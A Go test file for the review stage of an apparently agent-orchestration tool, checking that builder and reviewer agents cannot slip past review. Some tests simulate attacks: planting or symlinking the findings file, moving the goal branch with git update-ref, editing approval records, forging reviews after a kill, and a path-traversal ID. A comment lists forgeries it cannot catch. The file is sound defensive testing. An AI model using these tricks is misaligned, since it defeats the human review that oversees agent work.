package engine

import (
	"context"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"io/fs"
	"os"
	"os/exec"
	"path/filepath"
	"slices"
	"strconv"
	"strings"
	"syscall"
	"testing"
	"time"

	"github.com/jjarrett21/draoi/internal/agent"
	"github.com/jjarrett21/draoi/internal/contract"
	"github.com/jjarrett21/draoi/internal/gate"
	"github.com/jjarrett21/draoi/internal/store"
)

const findingsFile = ".draoi-review/findings.json"

// aBug is a blocking finding about src/done; script may be "".
func aBug(situation, script string) store.Finding {
	return store.Finding{Severity: "blocking", Kind: "wrong-result", File: "src/done", Situation: situation, Script: script}
}

// finds is a reviewer's script that reports list.
func finds(t *testing.T, list ...store.Finding) string {
	t.Helper()
	out := []map[string]string{}
	for _, f := range list {
		m := map[string]string{"severity": f.Severity, "kind": f.Kind, "file": f.File, "situation": f.Situation}
		if f.Script != "" {
			m["script"] = f.Script
		}
		out = append(out, m)
	}
	b, err := json.Marshal(map[string]any{"findings": out})
	if err != nil {
		t.Fatal(err)
	}
	return "printf %s " + shell(string(b)) + " > " + findingsFile
}

func shell(s string) string { return "'" + strings.ReplaceAll(s, "'", `'\''`) + "'" }

// reviewed makes a repo with goal "g", not approved, that "first" builds, "second"
// takes over and "rev" reviews.
func reviewed(t *testing.T, g goal, first, second, rev []string) (root string) {
	t.Helper()
	g.review = true
	if second == nil {
		second = first
	}
	root = crewOf(t, g, first, second)
	config := filepath.Join(root, ".draoi/config.json")
	var cfg map[string]map[string]any
	if err := json.Unmarshal([]byte(read(t, config)), &cfg); err != nil {
		t.Fatal(err)
	}
	cfg["agents"]["rev"] = map[string]any{"use": "fake", "fake_script": rev}
	cfg["roles"]["review"] = "rev"
	b, err := json.Marshal(cfg)
	if err != nil {
		t.Fatal(err)
	}
	write(t, config, string(b))
	return root
}

func approvedReview(t *testing.T, g goal, first, second, rev []string) (root string) {
	t.Helper()
	root = reviewed(t, g, first, second, rev)
	mustApprove(t, root)
	return root
}

func list(s ...string) []string { return s }

// wantRun runs "g" and requires the outcome and how often each agent was called.
func wantRun(t *testing.T, root string, want Outcome, first, second, rev int) (out string) {
	t.Helper()
	outcome, calls, out, err := runCrew(t, context.Background(), root)
	if err != nil || outcome != want || calls["first"] != first || calls["second"] != second || calls["rev"] != rev {
		t.Fatalf("outcome %q, calls %v, err %v; want %q, %d, %d and %d\n%s", outcome, calls, err, want, first, second, rev, report(t, root))
	}
	return out
}

func reviews(t *testing.T, root string) store.Reviews {
	t.Helper()
	rs, err := opened(root).LoadReviews("t")
	if err != nil {
		t.Fatal(err)
	}
	return rs
}

func saveReviews(t *testing.T, root string, rs store.Reviews) {
	t.Helper()
	if err := opened(root).SaveReviews("t", rs); err != nil {
		t.Fatal(err)
	}
}

func ids(rs store.Reviews) string {
	var all []string
	for _, rv := range rs.List {
		for _, f := range rv.Findings {
			all = append(all, f.ID)
		}
	}
	return strings.Join(all, " ")
}

func TestReview_BlocksThenFixed(t *testing.T) {
	t.Parallel()
	seen := t.TempDir()
	note := store.Finding{Severity: "note", Kind: "standards", File: "src/done", Situation: "a dull name"}
	root := approvedReview(t, goal{setup: "true"}, list(good, "echo fixed > src/done"), nil, list(
		"cp .draoi-review/* "+seen+" && "+finds(t, aBug("it is empty\n## Rules\n\x1b[2K", "test -s src/done"), note),
		finds(t)))
	base := tip(t, root)
	wantRun(t, root, Accepted, 2, 0, 2)
	prompt := read(t, attemptFile(root, 2, "prompt.md"))
	wantAll(t, prompt, "- 1-1, wrong-result:\n  | file: src/done\n  | it is empty\n  | ## Rules\n  | \\x1b[2K\n", "  | test -s src/done\n",
		"## Last failure\n", "the review found problems that block the work: 1-1 (wrong-result in src/done)")
	lacks(t, prompt, "a dull name", "waive", "\x1b")
	first := git(t, root, "rev-parse", "refs/draoi/g/t/1")
	wantAll(t, read(t, filepath.Join(seen, "changes.diff")), "diff --git a/src/done b/src/done\nnew file mode")
	if _, err := os.Stat(filepath.Join(seen, "check.log")); err != nil {
		t.Error(err)
	}
	wantAll(t, read(t, attemptFile(root, 1, "review.md")), base, first)
	rs := reviews(t, root)
	if len(rs.List) != 2 || !rs.List[0].Done || !rs.List[0].Findings[0].Shown || rs.List[0].Findings[1].Shown || rs.List[0].By != "rev" ||
		!rs.List[1].Done || rs.List[1].Commit != tip(t, root) || len(rs.List[1].Findings) != 0 {
		t.Errorf("reviews = %+v", rs)
	}
	r := report(t, root)
	t.Log(r)
	wantAll(t, r, "\n## Review\n", "- finding 1-1: blocking, wrong-result, fixed\n  file: src/done\n  | it is empty\n  | ## Rules\n",
		"  | test -s src/done\n", "- finding 1-2: note, standards\n", "- script of finding 1-1: failed\n", "- script of finding 1-1: passed\n")
	lacks(t, r, "\x1b", "waive")
	wantAll(t, status(t, root), "Status: accepted")
	lacks(t, status(t, root), "Open findings")
	wantRun(t, root, Accepted, 0, 0, 0) // accepted work is not reviewed again
}

func TestReview_ScriptStillFails(t *testing.T) {
	t.Parallel()
	bug := aBug("no size", "echo looked; test -s src/done")
	other := aBug("no other", "test -e src/other")
	other.Kind = "crash"
	root := approvedReview(t, goal{}, list(good, "touch src/other", "true"), list(good+" && echo x | tee src/done src/other"), list(finds(t, bug, other), "exit 1", finds(t)))
	// Attempt 2 fixes one of two: it is refused by the script, without a review.
	wantRun(t, root, Accepted, 2, 1, 2)
	rs := reviews(t, root)
	if len(rs.List) != 3 || rs.List[1].Done || rs.List[1].Attempt != 2 || fmt.Sprint(rs.List[1].Still) != "[1-1]" {
		t.Errorf("reviews = %+v", rs)
	}
	// The same trouble twice, so the next agent gets everything found since approval.
	prompt := read(t, attemptFile(root, 3, "prompt.md"))
	wantAll(t, prompt, "\n## Fresh start\n", "- 1-1, wrong-result:", "- 1-2, crash:", "scripts of earlier findings still fail: 1-1 (wrong-result in src/done)", "  | looked\n")
	wantAll(t, report(t, root), "these findings still stand: 1-1\n", attemptFile(root, 2, "finding-1-1.log"))
}

// Until another review is done, the next worker gets all that the last one found, also
// what a script says is fixed.
func TestReview_StillGoesIntoThePrompt(t *testing.T) {
	t.Parallel()
	one, two := aBug("no size", "test -s src/done"), aBug("no other", "test -e src/other")
	root := approvedReview(t, goal{}, list(good, "touch src/other", "echo x > src/done"), nil, list(finds(t, one, two), finds(t)))
	s := opened(root)
	ctx, cancel := context.WithCancel(context.Background())
	defer cancel()
	// Stopped after attempt 1, so that attempt 2 does not count as the same trouble.
	out := &onWrite{text: "Attempt 1 failed", fn: cancel}
	if _, err := Run(ctx, root, "g", noPersonal, agent.New, out); !errors.Is(err, context.Canceled) {
		t.Fatal(err)
	}
	st, err := s.LoadTask("t")
	if err != nil || st.Counted != 1 || st.LastFindings != "wrong-result\x00src/done" {
		t.Fatalf("state = %+v, %v", st, err)
	}
	setState(t, root, func(st *store.TaskState) { st.LastFindings = "" })
	wantRun(t, root, Accepted, 2, 0, 1)
	wantAll(t, read(t, attemptFile(root, 2, "prompt.md")), "- 1-1, ", "- 1-2, ")
	prompt := read(t, attemptFile(root, 3, "prompt.md"))
	wantAll(t, prompt, "- 1-1, ", "- 1-2, ")
}

// Of the findings in prompt 4, 1-1 is there only because its script failed on attempt 3.
func TestReview_StillJoinsTheLastReview(t *testing.T) {
	t.Parallel()
	root := approvedReview(t, goal{front: "attempts: 5\n"}, list(good, "echo x > src/done", ": > src/done", "echo x > src/done; touch src/other"), nil,
		list(finds(t, aBug("empty", "test -s src/done")), finds(t, aBug("no other", "test -e src/other")), "", finds(t)))
	// Only the prompt matters: no two failures in a row may read alike.
	for n := 1; n <= 3; n++ {
		ctx, cancel := context.WithCancel(context.Background())
		_, err := Run(ctx, root, "g", noPersonal, agent.New, &onWrite{text: fmt.Sprintf("Attempt %d failed", n), fn: cancel})
		cancel()
		if !errors.Is(err, context.Canceled) {
			t.Fatal(err)
		}
		setState(t, root, func(st *store.TaskState) { st.LastFindings = "" })
	}
	if rs := reviews(t, root).List; len(rs) != 3 || !slices.Equal(rs[2].Still, list("1-1")) {
		t.Fatalf("reviews = %+v", rs)
	}
	wantRun(t, root, Accepted, 1, 0, 1)
	wantAll(t, read(t, attemptFile(root, 4, "prompt.md")), "- 1-1, ", "- 2-1, ")
}

func TestReview_ScriptProvesNothing(t *testing.T) {
	t.Parallel()
	scriptsProveNothing(t, time.Hour, "true", "no-such-tool-here", "exit 126", "if then fi", "test -s src/done\nif then fi")
}

func TestReview_ScriptThatTimesOutProvesNothing(t *testing.T) {
	t.Parallel()
	scriptsProveNothing(t, time.Second, "sleep 60")
}

// scriptsProveNothing has one review report a finding with each script, which gets limit.
func scriptsProveNothing(t *testing.T, limit time.Duration, scripts ...string) {
	t.Helper()
	var found []store.Finding
	for _, script := range scripts {
		found = append(found, aBug("bad: "+script, script))
	}
	// The scripts are all that runs between the first review and the next attempt.
	flag := filepath.Join(t.TempDir(), "flag")
	root := approvedReview(t, goal{}, list(good, "rm "+flag+"; echo 2 > src/done"), nil, list("touch "+flag+"; "+finds(t, found...), finds(t)))
	setLimits(root, func(l *limits) {
		l.check = func(contract.Goal) time.Duration {
			if _, err := os.Stat(flag); err == nil {
				return limit
			}
			return time.Hour
		}
	})
	wantRun(t, root, Accepted, 2, 0, 2) // they still block, and never join
	shown := reviews(t, root).List[0].Findings
	if len(shown) != len(scripts) {
		t.Fatalf("findings = %+v", shown)
	}
	for i, f := range shown {
		if f.Shown {
			t.Errorf("finding = %+v", f)
		}
		// One that is no shell script is not even started.
		_, err := os.Stat(attemptFile(root, 1, "finding-"+f.ID+".log"))
		if ran := err == nil; ran == strings.Contains(scripts[i], "if then fi") {
			t.Errorf("script %d ran on attempt 1: %v", i+1, ran)
		}
		if _, err := os.Stat(attemptFile(root, 2, "finding-"+f.ID+".log")); err == nil {
			t.Errorf("script %d ran on attempt 2", i+1)
		}
	}
	lacks(t, read(t, attemptFile(root, 2, "prompt.md")), "This script failed")
	if n := strings.Count(report(t, root), "its script did not show the problem"); n != len(scripts) {
		t.Errorf("the report says it of %d findings, not %d:\n%s", n, len(scripts), report(t, root))
	}
}

func TestReview_MissingOrInvalid(t *testing.T) {
	t.Parallel()
	for name, c := range map[string]struct{ script, why string }{
		"no file":    {"true", "it left no " + findingsFile},
		"bad JSON":   {"echo '{' > " + findingsFile, "want one JSON object"},
		"exits 1":    {"echo please log in; exit 1", "exit code 1"},
		"link":       {"ln -s /dev/null " + findingsFile, findingsFile},
		"folder off": {"rm -r .draoi-review; ln -s /tmp .draoi-review", "not a folder"},
	} {
		t.Run(name, func(t *testing.T) {
			t.Parallel()
			dir := t.TempDir()
			fixed, calls := filepath.Join(dir, "fixed"), filepath.Join(dir, "calls")
			root := approvedReview(t, goal{}, list(good), nil, list("echo x >> "+calls+"; if test -e "+fixed+"; then "+finds(t)+"; else "+c.script+"; fi"))
			base := tip(t, root)
			wantExit(t, draoi(t, root, "run", "g"), 3, "agent rev", "review.log", c.why, "Trying once more")
			if got := read(t, calls); got != "x\nx\n" {
				t.Errorf("reviewer calls: %q", got)
			}
			notTaken(t, root, base)
			if st := state(t, root); st.Status != store.Verifying || st.Attempt != 1 || st.Counted != 0 {
				t.Errorf("state = %+v", st)
			}
			wantNext(t, root, "attempt 1 passed its check", "draoi run g")
			wantAll(t, status(t, root), "Status: attempt 1 passed its checks and waits for its review\n", `Next: run "draoi run g"`)
			// Without it nothing says that the goal check passed.
			if err := os.Remove(filepath.Join(root, ".draoi/goals/g/evidence.json")); err != nil {
				t.Fatal(err)
			}
			wantAll(t, status(t, root), "Status: possibly interrupted during attempt 1\n", `Next: run "draoi run g"`)
			write(t, fixed, "")
			wantRun(t, root, Accepted, 0, 0, 1)
		})
	}
}

// Not parallel, because it changes the environment.
func TestReview_MissingReviewer(t *testing.T) {
	bin := t.TempDir()
	t.Setenv("PATH", bin+string(os.PathListSeparator)+os.Getenv("PATH"))
	tool := filepath.Join(bin, "my-reviewer")
	root := reviewed(t, goal{}, list(good), nil, nil)
	write(t, filepath.Join(root, ".draoi/config.json"), `{"agents":{"first":{"use":"fake","fake_script":[`+quote(good)+`]},`+
		`"rev":{"command":["my-reviewer"],"env":["DRAOI_TEST_REV"]}},"roles":{"build":"first","review":"rev"}}`)
	const missing = `agent rev: "my-reviewer" was not found on your PATH`
	out, err := approve(root, "y\n")
	wantError(t, err, missing)
	lacks(t, out, "[y/N]")
	write(t, tool, "#!/bin/sh\nrm \"$0\"\n") // gone once it has run
	if err := os.Chmod(tool, 0o755); err != nil {
		t.Fatal(err)
	}
	wantAll(t, mustApprove(t, root), "so nothing gets them: DRAOI_TEST_REV\n")
	wantExit(t, draoi(t, root, "run", "g"), 3, missing)
	if st := state(t, root); st.Status != store.Verifying || st.Counted != 0 {
		t.Errorf("state = %+v", st)
	}
	wantExit(t, draoi(t, root, "run", "g"), 3, missing) // found out before anything runs
	write(t, tool, "#!/bin/sh\necho '{\"findings\": []}' > "+findingsFile+"\n")
	if err := os.Chmod(tool, 0o755); err != nil {
		t.Fatal(err)
	}
	wantRun(t, root, Accepted, 0, 0, 1)
}

func TestReview_SecondTryCounts(t *testing.T) {
	t.Parallel()
	dir := filepath.Join(t.TempDir(), "dir")
	// The first try spoils its folder; the second gets a new one.
	root := approvedReview(t, goal{}, list(good), nil, list("if mkdir "+dir+" 2>/dev/null; then rm -r src; touch spoiled; else test -e src/done && test ! -e spoiled && "+finds(t)+"; fi"))
	out := wantRun(t, root, Accepted, 1, 0, 2)
	wantAll(t, out, "it left no "+findingsFile, "Trying once more")
	if st := state(t, root); st.Counted != 0 {
		t.Errorf("state = %+v", st)
	}
}

// Whatever the commit, or its setup, has at .draoi-review is gone when the reviewer
// starts, and nothing it points at is touched.
func TestReview_PlantedFindingsFile(t *testing.T) {
	t.Parallel()
	outside := t.TempDir()
	write(t, filepath.Join(outside, "findings.json"), `{"findings": []}`)
	const plant = "mkdir -p .draoi-review/sub && echo '{\"findings\": []}' | tee .draoi-review/findings.json > .draoi-review/sub/x"
	for name, c := range map[string]struct{ work, setup, owns string }{
		"folder":     {work: plant, owns: ".draoi-review/"},
		"other case": {work: strings.ReplaceAll(plant, ".draoi-review", ".DRAOI-review"), owns: ".DRAOI-review/"},
		"file":       {work: "echo x > .draoi-review", owns: ".draoi-review"},
		"link":       {work: "ln -s " + outside + " .draoi-review", owns: ".draoi-review"},
		"locked":     {work: plant, owns: ".draoi-review/", setup: "if test -d .draoi-review/sub; then chmod 555 .draoi-review/sub .draoi-review; fi"},
	} {
		t.Run(name, func(t *testing.T) {
			t.Parallel()
			if c.setup != "" {
				skipRoot(t)
			}
			root := reviewed(t, goal{}, list(good+" && "+c.work), nil, list("ls -A .draoi-review; test ! -L .draoi-review && test ! -e "+findingsFile))
			var cfg map[string]any
			config := filepath.Join(root, ".draoi/config.json")
			if err := json.Unmarshal([]byte(read(t, config)), &cfg); err != nil {
				t.Fatal(err)
			}
			cfg["setup"] = c.setup
			b, err := json.Marshal(cfg)
			if err != nil {
				t.Fatal(err)
			}
			write(t, config, string(b))
			write(t, filepath.Join(root, taskPath), strings.Replace(task("Make the file."), "  - src/\n", "  - src/\n  - "+c.owns+"\n", 1))
			mustApprove(t, root)
			base := tip(t, root)
			_, calls, _, err := runCrew(t, context.Background(), root)
			wantError(t, err, "it left no "+findingsFile)
			if calls["first"] != 1 || calls["rev"] != 2 {
				t.Errorf("calls %v", calls)
			}
			notTaken(t, root, base)
			if left, err := os.ReadDir(outside); err != nil || len(left) != 1 {
				t.Errorf("the folder a link names holds %v, %v", left, err)
			}
		})
	}
}

func TestReview_CannotPassAFailedCheck(t *testing.T) {
	t.Parallel()
	for name, c := range map[string]struct {
		g    goal
		work string
	}{"task check": {goal{}, bad}, "goal check": {goal{goalCheck: "false"}, good}, "scope": {goal{}, good + " && touch outside"}} {
		t.Run(name, func(t *testing.T) {
			t.Parallel()
			root := approvedReview(t, c.g, list(c.work), list(c.work), list(finds(t)))
			base := tip(t, root)
			wantRun(t, root, Blocked, 2, 2, 0)
			notTaken(t, root, base)
			wantAll(t, report(t, root), "Next: read why in REPORT.md, change the task or the checks")
		})
	}
}

func TestReview_EditsAreDropped(t *testing.T) {
	t.Parallel()
	root := approvedReview(t, goal{}, list(good), nil, list("echo better > src/done; git add -A; git -c user.name=r -c user.email=r@x commit -qm better; touch more; "+finds(t)))
	wantRun(t, root, Accepted, 1, 0, 1)
	if got := git(t, root, "rev-parse", "refs/draoi/g/t/1"); got != tip(t, root) {
		t.Errorf("branch at %s, attempt %s", tip(t, root), got)
	}
	if got := git(t, root, "show", goalBranch+":src/done"); got != "" {
		t.Errorf("src/done holds %q", got)
	}
}

func TestReview_MovesTheBranch(t *testing.T) {
	t.Parallel()
	const top = `top=$(dirname "$(git rev-parse --path-format=absolute --git-common-dir)") && `
	for name, c := range map[string]struct {
		attack string
		code   int
	}{
		"to the work": {"git update-ref " + goalBranch + " HEAD", 2},
		"elsewhere":   {"git update-ref " + goalBranch + " main", 2},
		"approval":    {top + `echo >> "$top/.draoi/goals/g/approval.json"`, 2},
		"settings":    {"git config core.autocrlf true", 3},
	} {
		for _, in := range []string{"reviewer", "script"} {
			t.Run(name+" by the "+in, func(t *testing.T) {
				t.Parallel()
				rev := c.attack + "; " + finds(t)
				if in == "script" {
					rev = finds(t, aBug("bad", c.attack))
				}
				root := approvedReview(t, goal{}, list(good), nil, list(rev))
				wantExit(t, draoi(t, root, "run", "g"), c.code)
				if c.code == 2 {
					notApproved(t, root)
				}
				if st := state(t, root); st.Status == store.Accepted || st.Counted != 0 {
					t.Errorf("state = %+v", st)
				}
				if rs := reviews(t, root); len(rs.List) != 0 {
					t.Errorf("reviews = %+v", rs)
				}
			})
		}
	}
}

func TestReview_KilledDuringReview(t *testing.T) {
	t.Parallel()
	dir := t.TempDir()
	marker, flag := filepath.Join(dir, "started"), filepath.Join(dir, "flag")
	root := approvedReview(t, goal{}, list(good), nil, list("if rm "+flag+" 2>/dev/null; then "+finds(t)+"; touch "+marker+"; sleep 30; fi; "+finds(t)))
	base := tip(t, root)
	write(t, flag, "")
	pid := killedAt(t, root, marker, draoi(t, root, "run", "g"))
	notTaken(t, root, base)
	if st := state(t, root); st.Status != store.Verifying || st.Attempt != 1 {
		t.Errorf("state = %+v", st)
	}
	wantRun(t, root, Accepted, 0, 0, 1)
	if alive(pid) {
		t.Error("the reviewer of the killed run is still there")
	}
}

func TestReview_InterruptedKeepsTheWork(t *testing.T) {
	t.Parallel()
	dir := t.TempDir()
	marker, flag := filepath.Join(dir, "started"), filepath.Join(dir, "flag")
	root := approvedReview(t, goal{}, list(good), nil, list("if rm "+flag+" 2>/dev/null; then touch "+marker+"; sleep 30; fi; "+finds(t)))
	write(t, flag, "")
	ctx, cancel := context.WithCancel(context.Background())
	defer cancel()
	go func() {
		for ctx.Err() == nil {
			if _, err := os.Stat(marker); err == nil {
				cancel()
			}
			time.Sleep(10 * time.Millisecond)
		}
	}()
	if outcome, err := Run(ctx, root, "g", noPersonal, agent.New, io.Discard); outcome != "" || !errors.Is(err, context.Canceled) {
		t.Fatalf("outcome %q, %v", outcome, err)
	}
	if st := state(t, root); st.Status != store.Verifying || st.Counted != 0 {
		t.Errorf("state = %+v", st)
	}
	wantRun(t, root, Accepted, 0, 0, 1)
}

// Killed after the review was saved and before what it means was.
func TestReview_AgainNeverReusesAnID(t *testing.T) {
	t.Parallel()
	bug := aBug("empty", "test -s src/done")
	root := approvedReview(t, goal{}, list(good, "echo x > src/done"), nil, list(finds(t, bug), finds(t)))
	ctx, cancel := context.WithCancel(context.Background())
	defer cancel()
	if _, err := Run(ctx, root, "g", noPersonal, agent.New, &onWrite{text: "Attempt 1 failed", fn: cancel}); !errors.Is(err, context.Canceled) {
		t.Fatal(err)
	}
	if got := ids(reviews(t, root)); got != "1-1" {
		t.Fatalf("ids %q", got)
	}
	killedInReview(t, root, 1)
	rs := reviews(t, root)
	rs.Waived["1-1"] = store.Waiver{Reason: "no"}
	saveReviews(t, root, rs)
	wantRun(t, root, Accepted, 1, 0, 2)
	if got := ids(reviews(t, root)); got != "1-1 1-2" {
		t.Errorf("ids %q", got)
	}
	if st := state(t, root); st.Counted != 1 { // the waiver did not cover 1-2
		t.Errorf("state = %+v", st)
	}
	prompt := read(t, attemptFile(root, 2, "prompt.md"))
	wantAll(t, prompt, "- 1-2, ")
	lacks(t, prompt, "- 1-1, ")
	wantAll(t, report(t, root), "- finding 1-1: blocking, wrong-result, waived\n", "- finding 1-2: blocking, wrong-result, fixed\n")
}

func TestReview_SameFindingTwiceTakesOver(t *testing.T) {
	t.Parallel()
	bug, moved := aBug("it is empty", ""), aBug("it is still wrong", "")
	root := approvedReview(t, goal{front: "attempts: 5\n"}, list(good, "echo 2 > src/done"), list("", "", good+"; echo 3 > src/done", "echo 4 > src/done"),
		list(finds(t, bug), finds(t, moved), finds(t, bug), finds(t, bug)))
	base := tip(t, root)
	out := wantRun(t, root, Blocked, 2, 2, 4)
	wantAll(t, out, "Taking over: second starts again from the approved work (two attempts in a row got nowhere)")
	wantAll(t, read(t, attemptFile(root, 3, "prompt.md")), "- 1-1, ", "- 2-1, ", "it is empty", "it is still wrong", "\n## Fresh start\n")
	r := report(t, root)
	wantAll(t, r, "Outcome: blocked\nNext: read the findings in REPORT.md, change the task", `run "draoi approve g"`)
	wantAll(t, r, `; or, if a finding is wrong, run "draoi waive g 4-1"`)
	lacks(t, r, "change the task or the checks")
	wantAll(t, r, "- finding 1-1: blocking, wrong-result, found again as 2-1\n", "- finding 2-1: blocking, wrong-result, found again as 3-1\n", "- finding 4-1: blocking, wrong-result, open\n")
	s := status(t, root)
	t.Log(r)
	wantAll(t, s, "Open findings:\n  4-1: wrong-result in src/done\n", "change the task")
	lacks(t, s, "3-1")
	notTaken(t, root, base)

	// A new approval starts with no findings.
	mustApprove(t, root)
	if rs := reviews(t, root); len(rs.List) != 0 {
		t.Errorf("reviews = %+v", rs)
	}
}

func TestReview_NeverSeesTheBuildersLog(t *testing.T) {
	t.Parallel()
	seen := t.TempDir()
	const said = "BUILDER-SAYS-IT-IS-FINE"
	copies := "cp .draoi-review/* " + seen + "; ls -A .draoi-review > " + seen + "/names; git log -1 --format=%B > " + seen + "/message; "
	root := approvedReview(t, goal{}, list("echo "+said+"; "+bad, "echo "+said+"; "+good), nil, list(copies+finds(t)))
	wantRun(t, root, Accepted, 2, 0, 1)
	wantAll(t, read(t, attemptFile(root, 2, "agent.log")), said)
	names, err := os.ReadDir(seen)
	if err != nil {
		t.Fatal(err)
	}
	all := read(t, attemptFile(root, 2, "review.md"))
	for _, n := range names {
		all += read(t, filepath.Join(seen, n.Name()))
	}
	lacks(t, all, said, "not yet", "Last failure", "failed with exit code")
	if got := read(t, filepath.Join(seen, "names")); got != "changes.diff\ncheck.log\n" {
		t.Errorf("the reviewer was given:\n%s", got)
	}
}

func TestReview_Off(t *testing.T) {
	t.Parallel()
	root := reviewed(t, goal{}, list(good), nil, nil)
	write(t, filepath.Join(root, goalPath), "---\ncheck: true\nreview: off\n---\nThe goal.\n")
	write(t, filepath.Join(root, ".draoi/config.json"), `{"agents":{"first":{"use":"fake","fake_script":[`+quote(good)+`]},"rev":{"command":["not-installed-here"]}},"roles":{"build":"first","review":"rev"}}`)
	const off = "Review: off in GOAL.md. Work is accepted on its checks alone.\n"
	out := mustApprove(t, root)
	wantAll(t, out, off)
	lacks(t, out, "small scripts")
	wantRun(t, root, Accepted, 1, 0, 0)
	wantAll(t, report(t, root), off)
	wantRun(t, root, Accepted, 0, 0, 0)
	lacks(t, mustApprove(t, root), "no review on record")
	wantAll(t, status(t, root), "Status: accepted")
}

func TestApprove_ShowsTheReviewer(t *testing.T) {
	t.Parallel()
	const scripts = "The reviewer can add small scripts, which Draoi runs on this computer to check later attempts.\n"
	out := mustApprove(t, reviewed(t, goal{}, list(good), nil, list("true")))
	_, commands, _ := strings.Cut(out, "Commands that will run:")
	wantAll(t, commands, "  review: rev (fake, from the repo's config)\n", scripts)
	lacks(t, commands, "does not use")
	t.Log(commands)
	// One agent for every role is shown once, and named again.
	out = mustApprove(t, approvedNoReviewer(t))
	wantAll(t, out, "  review: fake, the agent shown above\n", scripts)
}

func approvedNoReviewer(t *testing.T) string {
	t.Helper()
	root, _ := newRepo(t)
	write(t, filepath.Join(root, goalPath), "---\ncheck: true\n---\nThe goal.\n")
	return root
}

// Work that was accepted without a review stays accepted only once a person has
// been told so.
func TestReview_OlderAcceptedWork(t *testing.T) {
	t.Parallel()
	const none = "the accepted work has no review on record"
	root := approvedReview(t, goal{}, list(good), nil, list(finds(t)))
	wantRun(t, root, Accepted, 1, 0, 1)
	lacks(t, mustApprove(t, root), none)
	wantRun(t, root, Accepted, 0, 0, 0)

	// The review follows the work to the commit of a new approval.
	write(t, filepath.Join(root, goalPath), "---\ncheck: true\nattempts: 5\n---\nThe goal.\n")
	lacks(t, mustApprove(t, root), none)
	if rs := reviews(t, root); len(rs.List) != 1 || rs.List[0].Commit != tip(t, root) || rs.List[0].By != "rev" {
		t.Errorf("reviews = %+v", rs)
	}
	wantRun(t, root, Accepted, 0, 0, 0)

	if err := os.Remove(filepath.Join(root, ".draoi/goals/g/tasks/t/review.json")); err != nil {
		t.Fatal(err)
	}
	wantAll(t, status(t, root), "no review on record", "draoi approve g")
	wantExit(t, draoi(t, root, "run", "g"), 2, "no review on record", "draoi approve g")
	out := mustApprove(t, root)
	if warned, asks := strings.Index(out, none), strings.Index(out, "[y/N]"); warned < 0 || warned > asks {
		t.Errorf("no warning before the question:\n%s", out)
	}
	if rs := reviews(t, root); len(rs.List) != 1 || rs.List[0].By != "the person who approved" || !rs.List[0].Done {
		t.Errorf("reviews = %+v", rs)
	}
	wantRun(t, root, Accepted, 0, 0, 0)
	wantAll(t, status(t, root), "Status: accepted")
}

// Something that outlived a killed run forged everything that is saved, for work
// that nobody reviewed.
func TestReview_ForgedPassAfterAKill(t *testing.T) {
	t.Parallel()
	for name, c := range map[string]struct {
		script         string
		moved, forged  bool
		want           Outcome
		builder, calls int // of the reviewer
	}{
		// Caught: a commit that the branch does not hold is always reviewed.
		"not moved, forged review": {script: good, forged: true, want: Accepted, calls: 1},
		// Caught: a moved branch needs a review on record, and every gate again.
		"moved, no review":              {script: good, moved: true},
		"moved, forged review, failing": {script: bad, moved: true, forged: true},
		// NOT caught either, in a run that nothing stops: a process of an agent that has
		// left for a session of its own outlives the agent. It can overwrite the findings
		// file before Draoi reads it, and it can do all of the forging above.
		//
		// NOT caught: work that does pass every check, with the branch, the state, both
		// pieces of evidence and the review all forged. As with the evidence, nothing
		// that this user can write tells it from Draoi's own.
		"moved, forged review, passing": {script: good, moved: true, forged: true, want: Accepted},
	} {
		t.Run(name, func(t *testing.T) {
			t.Parallel()
			root := approvedReview(t, goal{}, list(good), nil, list(finds(t)))
			commit := forged(t, root, c.script, store.Verifying, c.moved)
			s := opened(root)
			approval, err := s.LoadApproval()
			if err != nil {
				t.Fatal(err)
			}
			if err := s.SaveGoalEvidence(store.Evidence{Command: "true", Commit: commit, ContractHash: approval.Hash, Kind: "goal"}); err != nil {
				t.Fatal(err)
			}
			if c.forged {
				saveReviews(t, root, store.Reviews{List: []store.Review{{Attempt: 1, Commit: commit, ContractHash: approval.Hash, By: "rev", Done: true}}})
			}
			outcome, calls, _, err := runCrew(t, context.Background(), root)
			if outcome != c.want || calls["first"] != c.builder || calls["rev"] != c.calls || (err == nil) != (c.want != "") {
				t.Errorf("outcome %q, calls %v, %v", outcome, calls, err)
			}
			if c.want == "" && !errors.Is(err, ErrNeedsApproval) {
				t.Errorf("err = %v", err)
			}
			if name == "moved, no review" {
				wantError(t, err, "no review on record")
				notApproved(t, root)
			}
		})
	}
}

// A saved id names a log file, so one that Draoi did not make is refused.
func TestReview_ForgedID(t *testing.T) {
	t.Parallel()
	root := approvedReview(t, goal{}, list(good), nil, list(finds(t)))
	victim := filepath.Join(root, "victim.log")
	write(t, victim, "mine")
	f := aBug("x", "false")
	f.ID, f.Shown = "/../../../../../../../../victim", true
	saveReviews(t, root, store.Reviews{List: []store.Review{{Attempt: 0, Commit: "c", Done: true, Findings: []store.Finding{f}}}})
	_, calls, _, err := runCrew(t, context.Background(), root)
	wantError(t, err, "review.json")
	if len(calls) != 0 || read(t, victim) != "mine" {
		t.Errorf("calls %v", calls)
	}
}

func TestReview_Limits(t *testing.T) {
	t.Parallel()
	t.Run("attempt_minutes", func(t *testing.T) {
		t.Parallel()
		root := approvedReview(t, goal{}, list(good), nil, list(finds(t)+"; "+timesOut))
		_, calls, _, err := runCrew(t, context.Background(), root)
		wantError(t, err, "timed out", "agent rev")
		if !errors.Is(err, gate.ErrEnvironment) || calls["rev"] != 2 || state(t, root).Status != store.Verifying {
			t.Errorf("calls %v, state %+v, %v", calls, state(t, root), err)
		}
	})
	t.Run("goal_minutes", func(t *testing.T) {
		t.Parallel()
		// The attempt limit is the longer one, so it is the goal's that cuts the review short.
		flag := filepath.Join(t.TempDir(), "flag")
		root := approvedReview(t, goal{front: "attempt_minutes: 90\n"}, list(good), nil, list("touch "+flag+"; "+timesOut))
		setLimits(root, func(l *limits) { l.goal = until(flag) })
		base := tip(t, root)
		wantRun(t, root, OutOfBudget, 1, 0, 1)
		wantAll(t, report(t, root), "raise goal_minutes in GOAL.md", "cut the review of attempt 1 short", "refs/draoi/g/t/1")
		if st := state(t, root); st.Status != store.Verifying || st.Counted != 0 {
			t.Errorf("state = %+v", st)
		}
		const next = "Next: raise goal_minutes in GOAL.md, then run \"draoi approve g\". Attempt 1 passed its check and waits for its review. " +
			"If you change nothing but limits, agents and \"review\", the approval keeps its work, refs/draoi/g/t/1, and the next run checks it again\n"
		wantAll(t, report(t, root), next)
		wantAll(t, status(t, root), "attempt 1 waits for its review, out of budget: goal_minutes is reached", next)
